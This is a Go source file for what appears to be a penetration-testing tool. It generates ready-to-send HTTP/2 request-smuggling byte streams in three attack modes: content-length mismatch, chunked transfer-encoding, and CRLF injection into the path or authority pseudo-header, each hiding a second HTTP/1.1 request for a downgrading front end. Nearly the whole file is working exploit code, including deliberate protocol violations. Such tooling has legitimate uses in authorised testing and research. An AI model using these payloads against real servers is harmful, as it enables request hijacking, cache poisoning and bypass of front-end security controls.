// Package obfuscation: deterministic binary HTTP/2 smuggling frame generator.
//
// The generator never touches a socket. It returns the exact byte stream a
// caller may write to an already dialed h2 connection, so every frame can be
// stored in an audit log and replayed byte-for-byte in Caido. Only the standard
// library is used: HPACK literal-without-indexing and the frame header are
// encoded here instead of delegating to a library that would normalize the
// malicious bytes.
package obfuscation

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"strconv"
	"strings"
)

// H2SmuggleMode selects one H2 -> HTTP/1.1 downgrade family.
type H2SmuggleMode string

const (
	// H2CLMismatch declares a short content-length in HEADERS while DATA
	// carries a complete second HTTP/1.1 request.
	H2CLMismatch H2SmuggleMode = "h2.cl"
	// H2TELowercase lowers the case of the transfer-encoding header value so a
	// strict front-end and a permissive back-end disagree on chunked framing.
	H2TELowercase H2SmuggleMode = "h2.te"
	// H2PseudoCRLF embeds a raw CRLF in an HPACK-encoded :path or :authority
	// value. A downgrading front-end that concatenates the value into an HTTP/1
	// request line creates a second header or request.
	H2PseudoCRLF H2SmuggleMode = "h2.pseudo-crlf"
)

var (
	ErrH2SmuggleMode  = errors.New("obfuscation: unknown h2 smuggle mode")
	ErrH2SmuggleInput = errors.New("obfuscation: invalid h2 smuggle input")
)

// H2BinaryOptions makes one generated stream reproducible. Empty fields take
// conservative defaults; no randomness is involved.
type H2BinaryOptions struct {
	Method    string
	Path      string
	Authority string
	Scheme    string
	// DeclaredLength is the value of the HTTP/2 content-length header. Zero is
	// the classic H2.CL form: the downgraded back-end reads no DATA body.
	DeclaredLength int
	// Body is the bytes the front-end consumes as the declared body. When
	// empty, a harmless sequence of 'A' bytes of DeclaredLength is generated.
	Body []byte
	// Smuggled is the HTTP/1.1 request hidden in the surplus DATA. It is always
	// written verbatim.
	Smuggled []byte
	// PseudoTarget selects "path" (default) or "authority" for H2PseudoCRLF.
	PseudoTarget string
	// Tag is an optional isolation canary added to the generated canary path.
	Tag string
}

const (
	h2ClientPreface   = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
	frameData         = byte(0x0)
	frameHeaders      = byte(0x1)
	frameSettings     = byte(0x4)
	frameWindowUpdate = byte(0x8)
	flagEndStream     = byte(0x1)
	flagEndHeaders    = byte(0x4)

	// maxH2FramePayload is the 24-bit frame length ceiling from RFC 9113 §4.1.
	maxH2FramePayload = 0xffffff
	// maxH2HPACKFieldBytes and maxH2HPACKBlockBytes are the local safety caps
	// for one literal field and for one HEADERS block. They are well under a
	// frame ceiling and keep a malformed generator input from producing a
	// header block a conforming peer is required to reject outright.
	maxH2HPACKFieldBytes = 16 << 10
	maxH2HPACKBlockBytes = 64 << 10
)

// H2Frame returns one complete HTTP/2 frame: a 9-byte header followed by the
// payload. Length and stream id are encoded big-endian as required by RFC 9113.
// An oversized payload or an illegal stream id is an error, never a silent
// truncation: a truncated smuggling frame would silently change the PoC.
func H2Frame(frameType, flags byte, streamID uint32, payload []byte) ([]byte, error) {
	return appendH2Frame(make([]byte, 0, 9+len(payload)), frameType, flags, streamID, payload)
}

// appendH2Frame is the only frame encoder in this package. SplitRecordWriter's
// H2 pacer and the binary smuggle generator both use it, so there is no second
// header layout to keep in sync.
func appendH2Frame(dst []byte, frameType, flags byte, streamID uint32, payload []byte) ([]byte, error) {
	if err := validateH2FrameHeader(frameType, streamID, len(payload)); err != nil {
		return dst, err
	}
	need := len(dst) + 9 + len(payload)
	if need < len(dst) {
		return dst, fmt.Errorf("%w: frame length overflow", ErrH2SmuggleInput)
	}
	if cap(dst) < need {
		grown := make([]byte, len(dst), need)
		copy(grown, dst)
		dst = grown
	}
	start := len(dst)
	dst = dst[:start+9]
	dst[start] = byte(len(payload) >> 16)
	dst[start+1] = byte(len(payload) >> 8)
	dst[start+2] = byte(len(payload))
	dst[start+3] = frameType
	dst[start+4] = flags
	binary.BigEndian.PutUint32(dst[start+5:start+9], streamID)
	return append(dst, payload...), nil
}

func validateH2FrameHeader(frameType byte, streamID uint32, payloadLen int) error {
	if payloadLen < 0 || payloadLen > maxH2FramePayload {
		return fmt.Errorf("%w: frame payload %d exceeds %d", ErrH2SmuggleInput, payloadLen, maxH2FramePayload)
	}
	if streamID&0x80000000 != 0 {
		return fmt.Errorf("%w: reserved bit set in stream id %#x", ErrH2SmuggleInput, streamID)
	}
	switch frameType {
	case frameSettings:
		if streamID != 0 {
			return fmt.Errorf("%w: SETTINGS frame requires stream id 0", ErrH2SmuggleInput)
		}
		if payloadLen%6 != 0 {
			return fmt.Errorf("%w: SETTINGS payload %d is not a multiple of 6", ErrH2SmuggleInput, payloadLen)
		}
	case frameWindowUpdate:
		// WINDOW_UPDATE may target the connection (stream 0) or one stream.
		if payloadLen != 4 {
			return fmt.Errorf("%w: WINDOW_UPDATE payload = %d, want 4", ErrH2SmuggleInput, payloadLen)
		}
	case frameData, frameHeaders:
		if streamID == 0 {
			return fmt.Errorf("%w: frame type %#x requires a non-zero stream id", ErrH2SmuggleInput, frameType)
		}
	}
	return nil
}

// H2ParsedFrame is the read-only view used by tests and by the audit decoder.
type H2ParsedFrame struct {
	Type     byte
	Flags    byte
	StreamID uint32
	Payload  []byte
}

// ParseH2Frames decodes a generated byte stream, skipping the client preface
// and allowing an optional TLS/ALPN-free prefix. It rejects truncated frames
// and frame headers that violate RFC 9113 before a caller can route them.
func ParseH2Frames(raw []byte) ([]H2ParsedFrame, error) {
	if len(raw) >= len(h2ClientPreface) && string(raw[:len(h2ClientPreface)]) == h2ClientPreface {
		raw = raw[len(h2ClientPreface):]
	}
	var out []H2ParsedFrame
	for len(raw) > 0 {
		if len(raw) < 9 {
			return nil, fmt.Errorf("%w: truncated frame header", ErrH2SmuggleInput)
		}
		n := int(raw[0])<<16 | int(raw[1])<<8 | int(raw[2])
		if len(raw) < 9+n {
			return nil, fmt.Errorf("%w: truncated frame payload", ErrH2SmuggleInput)
		}
		streamID := binary.BigEndian.Uint32(raw[5:9]) & 0x7fffffff
		if err := validateH2FrameHeader(raw[3], streamID, n); err != nil {
			return nil, err
		}
		out = append(out, H2ParsedFrame{
			Type:     raw[3],
			Flags:    raw[4],
			StreamID: streamID,
			Payload:  append([]byte(nil), raw[9:9+n]...),
		})
		raw = raw[9+n:]
	}
	return out, nil
}

// appendHpackLiteral encodes a literal header field without indexing. No
// Huffman coding is used: the field bytes stay inspectable in a raw capture.
func appendHpackLiteral(dst []byte, name, value string) ([]byte, error) {
	if len(name) == 0 || len(name) > maxH2HPACKFieldBytes {
		return dst, fmt.Errorf("%w: hpack name length %d", ErrH2SmuggleInput, len(name))
	}
	if len(value) > maxH2HPACKFieldBytes {
		return dst, fmt.Errorf("%w: hpack value length %d", ErrH2SmuggleInput, len(value))
	}
	dst = append(dst, 0x00)
	dst = appendHpackString(dst, name)
	return appendHpackString(dst, value), nil
}

// appendHpackString writes RFC 7541 §5.1 length prefix plus the raw bytes.
func appendHpackString(dst []byte, s string) []byte {
	n := len(s)
	if n < 127 {
		dst = append(dst, byte(n))
		return append(dst, s...)
	}
	dst = append(dst, 0x7f)
	remainder := n - 127
	for remainder >= 128 {
		dst = append(dst, byte(remainder%128)+0x80)
		remainder /= 128
	}
	dst = append(dst, byte(remainder))
	return append(dst, s...)
}

// DecodeH2HeaderFields decodes the literal-without-indexing fields produced by
// this package. It is deliberately narrow: dynamic table references are left
// to the caller's real h2 stack.
func DecodeH2HeaderFields(payload []byte) ([][2]string, error) {
	var out [][2]string
	for len(payload) > 0 {
		if payload[0]&0xc0 != 0 {
			return nil, fmt.Errorf("%w: unsupported hpack representation %#x", ErrH2SmuggleInput, payload[0])
		}
		payload = payload[1:]
		name, rest, err := decodeHpackString(payload)
		if err != nil {
			return nil, err
		}
		value, rest, err := decodeHpackString(rest)
		if err != nil {
			return nil, err
		}
		out = append(out, [2]string{name, value})
		payload = rest
	}
	return out, nil
}

func decodeHpackString(raw []byte) (string, []byte, error) {
	if len(raw) == 0 {
		return "", nil, fmt.Errorf("%w: empty hpack string", ErrH2SmuggleInput)
	}
	first := raw[0]
	n := int(first & 0x7f)
	raw = raw[1:]
	if n == 127 { // 7-bit prefix filled: the rest is a varint continuation
		shift := 0
		for {
			if len(raw) == 0 || shift > 21 {
				return "", nil, fmt.Errorf("%w: malformed hpack varint", ErrH2SmuggleInput)
			}
			b := raw[0]
			raw = raw[1:]
			n += int(b&0x7f) << shift
			if b&0x80 == 0 {
				break
			}
			shift += 7
		}
	}
	if n > maxH2HPACKFieldBytes {
		return "", nil, fmt.Errorf("%w: hpack string length %d exceeds %d", ErrH2SmuggleInput, n, maxH2HPACKFieldBytes)
	}
	if n < 0 || len(raw) < n {
		return "", nil, fmt.Errorf("%w: hpack string shorter than %d", ErrH2SmuggleInput, n)
	}
	return string(raw[:n]), raw[n:], nil
}

func normalizeH2Options(opts H2BinaryOptions) (H2BinaryOptions, error) {
	if opts.Method == "" {
		opts.Method = "POST"
	}
	if opts.Path == "" {
		opts.Path = "/"
	}
	if opts.Authority == "" {
		opts.Authority = "localhost"
	}
	if opts.Scheme == "" {
		opts.Scheme = "https"
	}
	if opts.DeclaredLength < 0 {
		return H2BinaryOptions{}, fmt.Errorf("%w: negative declared length", ErrH2SmuggleInput)
	}
	if opts.DeclaredLength > maxH2FramePayload {
		return H2BinaryOptions{}, fmt.Errorf("%w: declared length %d exceeds frame ceiling", ErrH2SmuggleInput, opts.DeclaredLength)
	}
	if len(opts.Body) > maxH2FramePayload || len(opts.Smuggled) > maxH2FramePayload {
		return H2BinaryOptions{}, fmt.Errorf("%w: body input exceeds frame ceiling", ErrH2SmuggleInput)
	}
	if len(opts.Smuggled) == 0 {
		opts.Smuggled = []byte("GET / HTTP/1.1\r\nHost: " + opts.Authority + "\r\n\r\n")
	}
	return opts, nil
}

type h2HeaderField struct{ name, value string }

// BuildH2BinarySmuggle returns the complete client byte stream for one mode:
// connection preface, an empty SETTINGS frame, one HEADERS frame and one DATA
// frame. The caller writes it to a single ALPN=h2 connection.
func BuildH2BinarySmuggle(mode H2SmuggleMode, opts H2BinaryOptions) ([]byte, error) {
	nopts, err := normalizeH2Options(opts)
	if err != nil {
		return nil, err
	}
	fields := []h2HeaderField{
		{":method", nopts.Method},
		{":scheme", nopts.Scheme},
		{":authority", nopts.Authority},
		{":path", nopts.Path},
	}
	body := append([]byte(nil), nopts.Body...)
	if len(body) < nopts.DeclaredLength {
		body = append(body, bytes.Repeat([]byte("A"), nopts.DeclaredLength-len(body))...)
	}

	// H2PseudoCRLF is the one deliberate RFC violation in this generator. Its
	// target field alone is exempt from value validation; field ordering,
	// uniqueness and every other pseudo-header remain strict.
	valueException := ""
	switch mode {
	case H2CLMismatch:
		fields = append(fields, h2HeaderField{"content-length", strconv.Itoa(nopts.DeclaredLength)})
		body = append(body, nopts.Smuggled...)
	case H2TELowercase:
		fields = append(fields, h2HeaderField{"transfer-encoding", "chunked"})
		body = append(body, []byte(strconv.FormatInt(int64(len(nopts.Smuggled)), 16)+"\r\n")...)
		body = append(body, nopts.Smuggled...)
		body = append(body, []byte("\r\n0\r\n\r\n")...)
	case H2PseudoCRLF:
		target := strings.ToLower(nopts.PseudoTarget)
		if target == "" {
			target = "path"
		}
		if target != "path" && target != "authority" {
			return nil, fmt.Errorf("%w: pseudo target %q", ErrH2SmuggleInput, nopts.PseudoTarget)
		}
		tag := nopts.Tag
		if tag == "" {
			tag = "omni"
		}
		var injected strings.Builder
		injected.WriteString("\r\nX-Omni-Tag: ")
		injected.WriteString(tag)
		injected.WriteString("\r\n")
		injected.Write(nopts.Smuggled)
		for i := range fields {
			if fields[i].name == ":"+target {
				fields[i].value += injected.String()
				valueException = fields[i].name
				break
			}
		}
		body = append(body, nopts.Smuggled...)
	default:
		return nil, fmt.Errorf("%w: %q", ErrH2SmuggleMode, mode)
	}
	if len(body) > maxH2FramePayload {
		return nil, fmt.Errorf("%w: DATA payload %d exceeds frame ceiling", ErrH2SmuggleInput, len(body))
	}
	if err := validateH2RequestFields(fields, valueException); err != nil {
		return nil, err
	}
	if err := validateGeneratedH2Frames(flagEndHeaders, flagEndStream, estimatedHpackSize(fields), len(body)); err != nil {
		return nil, err
	}

	headerBlock := make([]byte, 0, estimatedHpackSize(fields))
	for _, field := range fields {
		headerBlock, err = appendHpackLiteral(headerBlock, field.name, field.value)
		if err != nil {
			return nil, err
		}
	}
	if len(headerBlock) > maxH2HPACKBlockBytes {
		return nil, fmt.Errorf("%w: HEADERS block %d exceeds %d", ErrH2SmuggleInput, len(headerBlock), maxH2HPACKBlockBytes)
	}

	out := make([]byte, 0, len(h2ClientPreface)+27+len(headerBlock)+len(body))
	out = append(out, h2ClientPreface...)
	out, err = appendH2Frame(out, frameSettings, 0, 0, nil)
	if err != nil {
		return nil, err
	}
	out, err = appendH2Frame(out, frameHeaders, flagEndHeaders, 1, headerBlock)
	if err != nil {
		return nil, err
	}
	out, err = appendH2Frame(out, frameData, flagEndStream, 1, body)
	if err != nil {
		return nil, err
	}
	return out, nil
}

func estimatedHpackSize(fields []h2HeaderField) int {
	n := 0
	for _, field := range fields {
		// One representation byte plus two length prefixes and their varint
		// continuations; 10 bytes is a bounded upper allowance per string.
		n += 1 + len(field.name) + len(field.value) + 20
	}
	return n
}

func validateGeneratedH2Frames(headerFlags, dataFlags byte, headerLen, bodyLen int) error {
	if headerLen <= 0 || headerLen > maxH2HPACKBlockBytes {
		return fmt.Errorf("%w: HEADERS block length %d", ErrH2SmuggleInput, headerLen)
	}
	if bodyLen < 0 || bodyLen > maxH2FramePayload {
		return fmt.Errorf("%w: DATA length %d", ErrH2SmuggleInput, bodyLen)
	}
	if headerFlags&flagEndHeaders == 0 {
		return fmt.Errorf("%w: HEADERS frame missing END_HEADERS", ErrH2SmuggleInput)
	}
	if headerFlags&flagEndStream != 0 {
		return fmt.Errorf("%w: HEADERS frame closes the stream before DATA", ErrH2SmuggleInput)
	}
	if dataFlags&flagEndStream == 0 {
		return fmt.Errorf("%w: final DATA frame missing END_STREAM", ErrH2SmuggleInput)
	}
	if dataFlags&flagEndHeaders != 0 {
		return fmt.Errorf("%w: DATA frame sets END_HEADERS", ErrH2SmuggleInput)
	}
	return nil
}

func validateH2RequestFields(fields []h2HeaderField, valueException string) error {
	required := [...]string{":method", ":scheme", ":authority", ":path"}
	known := map[string]struct{}{
		":method": {}, ":scheme": {}, ":authority": {}, ":path": {},
	}
	seen := make(map[string]struct{}, len(fields))
	regularSeen := false
	for _, field := range fields {
		if strings.HasPrefix(field.name, ":") {
			if regularSeen {
				return fmt.Errorf("%w: pseudo-header %q after a regular field", ErrH2SmuggleInput, field.name)
			}
			if _, ok := known[field.name]; !ok {
				return fmt.Errorf("%w: unknown pseudo-header %q", ErrH2SmuggleInput, field.name)
			}
			if _, duplicate := seen[field.name]; duplicate {
				return fmt.Errorf("%w: duplicate pseudo-header %q", ErrH2SmuggleInput, field.name)
			}
			seen[field.name] = struct{}{}
			if field.name == valueException {
				continue
			}
			switch field.name {
			case ":method", ":scheme":
				if !isH2Token(field.value) {
					return fmt.Errorf("%w: invalid %s %q", ErrH2SmuggleInput, field.name, field.value)
				}
			case ":authority":
				if !isH2Authority(field.value) {
					return fmt.Errorf("%w: invalid :authority %q", ErrH2SmuggleInput, field.value)
				}
			case ":path":
				if !isH2Path(field.value) {
					return fmt.Errorf("%w: invalid :path %q", ErrH2SmuggleInput, field.value)
				}
			}
			continue
		}
		regularSeen = true
		if !isH2Token(field.name) || field.name != strings.ToLower(field.name) {
			return fmt.Errorf("%w: invalid regular field name %q", ErrH2SmuggleInput, field.name)
		}
		if !isH2FieldValue(field.value) {
			return fmt.Errorf("%w: invalid field value for %q", ErrH2SmuggleInput, field.name)
		}
	}
	for _, name := range required {
		if _, ok := seen[name]; !ok {
			return fmt.Errorf("%w: missing pseudo-header %q", ErrH2SmuggleInput, name)
		}
	}
	return nil
}

const h2TokenSeparators = "()<>@,;:\\\"/[]?={} \t"

func isH2Token(value string) bool {
	if value == "" {
		return false
	}
	for i := 0; i < len(value); i++ {
		c := value[i]
		if c <= 0x20 || c >= 0x7f || strings.IndexByte(h2TokenSeparators, c) >= 0 {
			return false
		}
	}
	return true
}

func isH2Authority(value string) bool {
	if value == "" {
		return false
	}
	for i := 0; i < len(value); i++ {
		c := value[i]
		if c <= 0x20 || c >= 0x7f || c == '/' || c == '?' || c == '#' {
			return false
		}
	}
	return true
}

func isH2Path(value string) bool {
	if value == "" || (value[0] != '/' && value != "*") {
		return false
	}
	for i := 0; i < len(value); i++ {
		c := value[i]
		if c <= 0x20 || c >= 0x7f || c == '#' {
			return false
		}
	}
	return true
}

func isH2FieldValue(value string) bool {
	for i := 0; i < len(value); i++ {
		switch value[i] {
		case 0, '\r', '\n', 0x7f:
			return false
		}
	}
	return true
}

// H2SmuggleModes returns the stable, ordered set of supported modes. It is used
// by the daemon to enumerate the binary without duplicating constants.
func H2SmuggleModes() []H2SmuggleMode {
	return []H2SmuggleMode{H2CLMismatch, H2TELowercase, H2PseudoCRLF}
}

// IsH2SmuggleMode reports whether mode is one of the generated families. Mode
// names are canonicalized so a config may use any letter case.
func IsH2SmuggleMode(mode string) bool {
	candidate := strings.ToLower(strings.TrimSpace(mode))
	for _, known := range H2SmuggleModes() {
		if string(known) == candidate {
			return true
		}
	}
	return false
}
